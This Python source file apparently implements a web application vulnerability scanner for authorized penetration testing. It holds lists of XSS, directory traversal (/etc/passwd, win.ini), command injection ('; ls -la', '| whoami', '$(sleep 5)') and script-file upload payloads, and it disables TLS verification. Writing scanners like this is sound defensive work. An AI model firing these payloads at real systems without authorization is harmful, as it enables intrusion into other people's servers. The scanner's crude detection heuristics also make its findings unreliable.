#!/usr/bin/env python3
"""
CyberSecToolKit - Web Application Security Testing Suite
Comprehensive web application vulnerability scanner for authorized penetration testing

AUTHORIZED USE ONLY - Requires explicit written authorization
Tests for XSS, CSRF, file upload vulnerabilities, directory traversal, and more

Implements README roadmap: Web application attack suite (v2.1)
"""

import sys
import os
import requests
from urllib.parse import urljoin, urlparse
from typing import Dict, List, Any, Optional
import time
from datetime import datetime
import json

# Add scripts to path
sys.path.insert(0, os.path.dirname(__file__))
from logging_utils import setup_logger
from authorization_service import get_auth_service
from config import config

# Setup logging
logger = setup_logger(__name__, 'web_app_security.log')

# Disable SSL warnings for testing (in production, handle certificates properly)
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


class WebAppSecurityScanner:
    """
    Comprehensive web application security scanner.

    Tests for common web vulnerabilities including XSS, CSRF, file upload
    issues, directory traversal, command injection, and other OWASP Top 10
    vulnerabilities.

    Attributes:
        target_url (str): Base URL of the target web application
        auth_service: Authorization service instance
        results (dict): Aggregated scan results
        timeout (int): Request timeout in seconds
    """

    def __init__(self, target_url: str, timeout: int = 10):
        """
        Initialize the web application security scanner.

        Args:
            target_url: Base URL of target application
            timeout: HTTP request timeout in seconds
        """
        self.target_url = target_url.rstrip('/')
        self.auth_service = get_auth_service()
        self.timeout = timeout
        self.results = {
            'target': target_url,
            'scan_time': datetime.now().isoformat(),
            'vulnerabilities': [],
            'tests_run': 0,
            'vulnerabilities_found': 0
        }

        # Parse target hostname for authorization
        self.hostname = urlparse(target_url).hostname or target_url

        logger.info(f"Web Application Security Scanner initialized")
        logger.info(f"Target: {target_url}")

    def _check_authorization(self) -> bool:
        """
        Check if scanning this target is authorized.

        Returns:
            True if authorized, False otherwise
        """
        if not self.auth_service.is_target_authorized(self.hostname):
            logger.error(f"Not authorized to scan {self.hostname}")
            logger.error("Add target to allowed_targets in config.yaml")
            return False
        return True

    def _add_vulnerability(self, vuln_type: str, severity: str,
                          description: str, payload: Optional[str] = None,
                          evidence: Optional[str] = None):
        """
        Record a discovered vulnerability.

        Args:
            vuln_type: Type of vulnerability (e.g., 'XSS', 'CSRF')
            severity: Severity level ('CRITICAL', 'HIGH', 'MEDIUM', 'LOW')
            description: Human-readable description
            payload: Attack payload that triggered the vulnerability
            evidence: Evidence of the vulnerability (response snippet, etc.)
        """
        vuln = {
            'type': vuln_type,
            'severity': severity,
            'description': description,
            'timestamp': datetime.now().isoformat()
        }

        if payload:
            vuln['payload'] = payload
        if evidence:
            vuln['evidence'] = evidence[:500]  # Limit evidence length

        self.results['vulnerabilities'].append(vuln)
        self.results['vulnerabilities_found'] += 1

        logger.warning(f"[{severity}] {vuln_type} vulnerability found: {description}")

    def test_xss_reflected(self) -> Dict[str, Any]:
        """
        Test for Reflected Cross-Site Scripting (XSS) vulnerabilities.

        Reflected XSS occurs when user input is immediately reflected back
        in the response without proper sanitization.

        Returns:
            Test results dictionary
        """
        logger.info("Testing for Reflected XSS vulnerabilities...")

        xss_payloads = [
            # Basic payloads
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg/onload=alert('XSS')>",

            # Encoded payloads
            "%3Cscript%3Ealert('XSS')%3C/script%3E",
            "<scr<script>ipt>alert('XSS')</scr</script>ipt>",

            # Event handler payloads
            "' onclick='alert('XSS')'",
            "\" onmouseover=\"alert('XSS')\"",

            # Advanced evasion
            "<iframe src=javascript:alert('XSS')>",
            "<body onload=alert('XSS')>",
        ]

        # Common parameter names to test
        test_params = ['q', 'search', 'query', 'keyword', 'name', 'id', 'page']

        vulnerabilities_found = 0

        for param in test_params:
            for payload in xss_payloads:
                self.results['tests_run'] += 1

                try:
                    # Test GET parameter
                    url = f"{self.target_url}?{param}={payload}"
                    response = requests.get(
                        url,
                        timeout=self.timeout,
                        verify=False,
                        allow_redirects=True
                    )

                    # Check if payload appears unescaped in response
                    if payload in response.text:
                        self._add_vulnerability(
                            vuln_type='Reflected XSS',
                            severity='HIGH',
                            description=f'XSS in parameter "{param}"',
                            payload=payload,
                            evidence=f"Payload reflected in response (HTTP {response.status_code})"
                        )
                        vulnerabilities_found += 1
                        break  # Found vuln in this param, move to next

                except requests.RequestException as e:
                    logger.debug(f"Request failed for {param}: {e}")
                    continue

                time.sleep(0.1)  # Rate limiting

        logger.info(f"XSS testing complete: {vulnerabilities_found} vulnerabilities found")

        return {
            'test': 'Reflected XSS',
            'payloads_tested': len(xss_payloads) * len(test_params),
            'vulnerabilities': vulnerabilities_found
        }

    def test_csrf(self) -> Dict[str, Any]:
        """
        Test for Cross-Site Request Forgery (CSRF) vulnerabilities.

        CSRF vulnerabilities allow attackers to perform unauthorized actions
        on behalf of authenticated users.

        Returns:
            Test results dictionary
        """
        logger.info("Testing for CSRF vulnerabilities...")

        # Common endpoints that might be vulnerable
        test_endpoints = [
            '/admin',
            '/api',
            '/login',
            '/update',
            '/delete',
            '/settings',
            '/profile'
        ]

        vulnerabilities_found = 0

        for endpoint in test_endpoints:
            self.results['tests_run'] += 1

            try:
                url = urljoin(self.target_url, endpoint)

                # Test if endpoint accepts state-changing requests without CSRF token
                response = requests.post(
                    url,
                    data={'test': 'data'},
                    timeout=self.timeout,
                    verify=False,
                    allow_redirects=False
                )

                # Check for common CSRF protection indicators
                has_csrf_token = False
                csrf_indicators = ['csrf', 'token', '_token', 'authenticity_token']

                # Check response headers
                for header, value in response.headers.items():
                    if any(indicator in header.lower() for indicator in csrf_indicators):
                        has_csrf_token = True
                        break

                # Check if endpoint accepts POST without token
                if response.status_code in [200, 201, 302] and not has_csrf_token:
                    self._add_vulnerability(
                        vuln_type='CSRF',
                        severity='MEDIUM',
                        description=f'Potential CSRF vulnerability at {endpoint}',
                        evidence=f"POST accepted without CSRF token (HTTP {response.status_code})"
                    )
                    vulnerabilities_found += 1

            except requests.RequestException as e:
                logger.debug(f"Request failed for {endpoint}: {e}")
                continue

            time.sleep(0.1)

        logger.info(f"CSRF testing complete: {vulnerabilities_found} potential vulnerabilities found")

        return {
            'test': 'CSRF',
            'endpoints_tested': len(test_endpoints),
            'vulnerabilities': vulnerabilities_found
        }

    def test_file_upload(self) -> Dict[str, Any]:
        """
        Test for insecure file upload vulnerabilities.

        Insecure file uploads can allow attackers to upload malicious files
        (e.g., web shells, malware) to the server.

        Returns:
            Test results dictionary
        """
        logger.info("Testing for file upload vulnerabilities...")

        # Common upload endpoints
        upload_endpoints = [
            '/upload',
            '/api/upload',
            '/file/upload',
            '/media/upload',
            '/admin/upload'
        ]

        # Test payloads with different extensions
        test_files = [
            ('test.php', 'text/php', '<?php echo "test"; ?>'),
            ('test.jsp', 'text/jsp', '<% out.println("test"); %>'),
            ('test.asp', 'text/asp', '<%="test"%>'),
            ('test.sh', 'text/x-sh', '#!/bin/bash\necho "test"'),
            ('test.exe', 'application/x-msdownload', 'MZ\x90\x00'),  # Fake PE header
        ]

        vulnerabilities_found = 0

        for endpoint in upload_endpoints:
            self.results['tests_run'] += 1

            try:
                url = urljoin(self.target_url, endpoint)

                # Try uploading each test file
                for filename, content_type, content in test_files:
                    files = {
                        'file': (filename, content, content_type)
                    }

                    response = requests.post(
                        url,
                        files=files,
                        timeout=self.timeout,
                        verify=False
                    )

                    # Check if upload was successful (potential vulnerability)
                    if response.status_code in [200, 201]:
                        # Check response for success indicators
                        success_indicators = ['success', 'uploaded', 'saved', 'file']
                        response_lower = response.text.lower()

                        if any(indicator in response_lower for indicator in success_indicators):
                            self._add_vulnerability(
                                vuln_type='Insecure File Upload',
                                severity='HIGH',
                                description=f'Potentially dangerous file upload accepted at {endpoint}',
                                payload=filename,
                                evidence=f"File with extension '{filename.split('.')[-1]}' accepted"
                            )
                            vulnerabilities_found += 1
                            break  # Found vuln at this endpoint

            except requests.RequestException as e:
                logger.debug(f"Request failed for {endpoint}: {e}")
                continue

            time.sleep(0.1)

        logger.info(f"File upload testing complete: {vulnerabilities_found} vulnerabilities found")

        return {
            'test': 'File Upload',
            'endpoints_tested': len(upload_endpoints),
            'vulnerabilities': vulnerabilities_found
        }

    def test_directory_traversal(self) -> Dict[str, Any]:
        """
        Test for directory traversal / path traversal vulnerabilities.

        Directory traversal allows attackers to access files outside the
        intended directory structure.

        Returns:
            Test results dictionary
        """
        logger.info("Testing for directory traversal vulnerabilities...")

        # Directory traversal payloads
        traversal_payloads = [
            '../../../etc/passwd',
            '..\\..\\..\\windows\\win.ini',
            '....//....//....//etc/passwd',
            '..%2F..%2F..%2Fetc%2Fpasswd',
            '..%252F..%252F..%252Fetc%252Fpasswd',
            '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd'
        ]

        # Common parameters that might be vulnerable
        test_params = ['file', 'path', 'page', 'include', 'template', 'document']

        vulnerabilities_found = 0

        for param in test_params:
            for payload in traversal_payloads:
                self.results['tests_run'] += 1

                try:
                    url = f"{self.target_url}?{param}={payload}"
                    response = requests.get(
                        url,
                        timeout=self.timeout,
                        verify=False
                    )

                    # Check for common file contents
                    unix_indicators = ['root:x:', 'daemon:', '/bin/bash']
                    windows_indicators = ['[extensions]', '; for 16-bit app support']

                    response_text = response.text.lower()

                    if any(indicator.lower() in response_text for indicator in unix_indicators + windows_indicators):
                        self._add_vulnerability(
                            vuln_type='Directory Traversal',
                            severity='CRITICAL',
                            description=f'Directory traversal in parameter "{param}"',
                            payload=payload,
                            evidence="System file contents exposed"
                        )
                        vulnerabilities_found += 1
                        break

                except requests.RequestException as e:
                    logger.debug(f"Request failed: {e}")
                    continue

                time.sleep(0.1)

        logger.info(f"Directory traversal testing complete: {vulnerabilities_found} vulnerabilities found")

        return {
            'test': 'Directory Traversal',
            'payloads_tested': len(traversal_payloads) * len(test_params),
            'vulnerabilities': vulnerabilities_found
        }

    def test_command_injection(self) -> Dict[str, Any]:
        """
        Test for OS command injection vulnerabilities.

        Command injection allows attackers to execute arbitrary system
        commands on the server.

        Returns:
            Test results dictionary
        """
        logger.info("Testing for command injection vulnerabilities...")

        # Command injection payloads
        injection_payloads = [
            '; ls -la',
            '& dir',
            '| whoami',
            '`id`',
            '$(sleep 5)',
            '; ping -c 3 127.0.0.1',
        ]

        test_params = ['cmd', 'exec', 'command', 'ping', 'host', 'ip']

        vulnerabilities_found = 0
        baseline_time = None

        for param in test_params:
            # Establish baseline response time
            try:
                url = f"{self.target_url}?{param}=test"
                start = time.time()
                requests.get(url, timeout=self.timeout, verify=False)
                baseline_time = time.time() - start
            except Exception:
                baseline_time = 1.0  # Default baseline

            for payload in injection_payloads:
                self.results['tests_run'] += 1

                try:
                    url = f"{self.target_url}?{param}={payload}"
                    start = time.time()
                    response = requests.get(
                        url,
                        timeout=self.timeout + 10,  # Allow time for sleep commands
                        verify=False
                    )
                    elapsed = time.time() - start

                    # Check for command output indicators
                    command_indicators = [
                        'root', 'uid=', 'gid=', 'total',  # Unix command outputs
                        'volume', 'directory',  # Windows command outputs
                    ]

                    # Time-based detection (e.g., sleep command)
                    time_based_vuln = 'sleep' in payload and elapsed > (baseline_time + 4)

                    # Output-based detection
                    output_based_vuln = any(
                        indicator in response.text.lower()
                        for indicator in command_indicators
                    )

                    if time_based_vuln or output_based_vuln:
                        self._add_vulnerability(
                            vuln_type='Command Injection',
                            severity='CRITICAL',
                            description=f'OS command injection in parameter "{param}"',
                            payload=payload,
                            evidence=f"Command executed ({'time-based' if time_based_vuln else 'output-based'} detection)"
                        )
                        vulnerabilities_found += 1
                        break

                except requests.RequestException as e:
                    logger.debug(f"Request failed: {e}")
                    continue

                time.sleep(0.1)

        logger.info(f"Command injection testing complete: {vulnerabilities_found} vulnerabilities found")

        return {
            'test': 'Command Injection',
            'payloads_tested': len(injection_payloads) * len(test_params),
            'vulnerabilities': vulnerabilities_found
        }

    def run_full_scan(self) -> Dict[str, Any]:
        """
        Run all web application security tests.

        Returns:
            Complete scan results
        """
        logger.info("=" * 70)
        logger.info("  Web Application Security Scan - Full Suite")
        logger.info("=" * 70)
        logger.info(f"Target: {self.target_url}")
        logger.info("")

        # Check authorization
        if not self._check_authorization():
            return {
                'error': 'Not authorized to scan this target',
                'target': self.target_url
            }

        scan_start = time.time()

        # Run all tests
        tests = [
            ("Reflected XSS", self.test_xss_reflected),
            ("CSRF", self.test_csrf),
            ("File Upload", self.test_file_upload),
            ("Directory Traversal", self.test_directory_traversal),
            ("Command Injection", self.test_command_injection),
        ]

        test_results = []

        for test_name, test_func in tests:
            logger.info(f"\n[+] Running {test_name} tests...")
            try:
                result = test_func()
                test_results.append(result)
                logger.info(f"    {test_name}: {result.get('vulnerabilities', 0)} vulnerabilities found")
            except Exception as e:
                logger.error(f"Error in {test_name} test: {e}")
                test_results.append({
                    'test': test_name,
                    'error': str(e)
                })

        scan_duration = time.time() - scan_start

        # Finalize results
        self.results['scan_duration_seconds'] = round(scan_duration, 2)
        self.results['test_results'] = test_results

        # Summary
        logger.info("")
        logger.info("=" * 70)
        logger.info("  Scan Summary")
        logger.info("=" * 70)
        logger.info(f"Target: {self.target_url}")
        logger.info(f"Tests Run: {self.results['tests_run']}")
        logger.info(f"Vulnerabilities Found: {self.results['vulnerabilities_found']}")
        logger.info(f"Scan Duration: {scan_duration:.2f} seconds")
        logger.info("")

        # Severity breakdown
        severity_counts = {'CRITICAL': 0, 'HIGH': 0, 'MEDIUM': 0, 'LOW': 0}
        for vuln in self.results['vulnerabilities']:
            severity_counts[vuln['severity']] += 1

        logger.info("Severity Breakdown:")
        for severity, count in severity_counts.items():
            if count > 0:
                logger.warning(f"  {severity}: {count}")

        logger.info("=" * 70)

        # Save results
        output_file = './logs/web_app_security_scan.json'
        os.makedirs('./logs', exist_ok=True)
        with open(output_file, 'w') as f:
            json.dump(self.results, f, indent=2)

        logger.info(f"\nResults saved to: {output_file}")

        return self.results


def main():
    """Main function for web application security scanner."""
    logger.info("=" * 70)
    logger.info("  CyberSecToolKit - Web Application Security Scanner")
    logger.info("=" * 70)
    logger.info("AUTHORIZED USE ONLY")
    logger.info("")

    # Get target URL from command line or use default
    if len(sys.argv) > 1:
        target_url = sys.argv[1]
    else:
        # Default to safe local test target
        target_url = "http://localhost"
        logger.info("No target specified, using default: http://localhost")
        logger.info("Usage: python3 web_app_security.py <target_url>")
        logger.info("")

    # Run scan
    scanner = WebAppSecurityScanner(target_url)
    results = scanner.run_full_scan()

    # Exit with appropriate code
    if results.get('error'):
        return 1

    # Return non-zero if critical/high vulns found
    if results.get('vulnerabilities_found', 0) > 0:
        severity_counts = {'CRITICAL': 0, 'HIGH': 0}
        for vuln in results.get('vulnerabilities', []):
            if vuln['severity'] in severity_counts:
                severity_counts[vuln['severity']] += 1

        if severity_counts['CRITICAL'] > 0 or severity_counts['HIGH'] > 0:
            logger.warning("\nCritical or High severity vulnerabilities found!")
            return 2

    logger.info("\nScan completed successfully")
    return 0


if __name__ == '__main__':
    sys.exit(main())
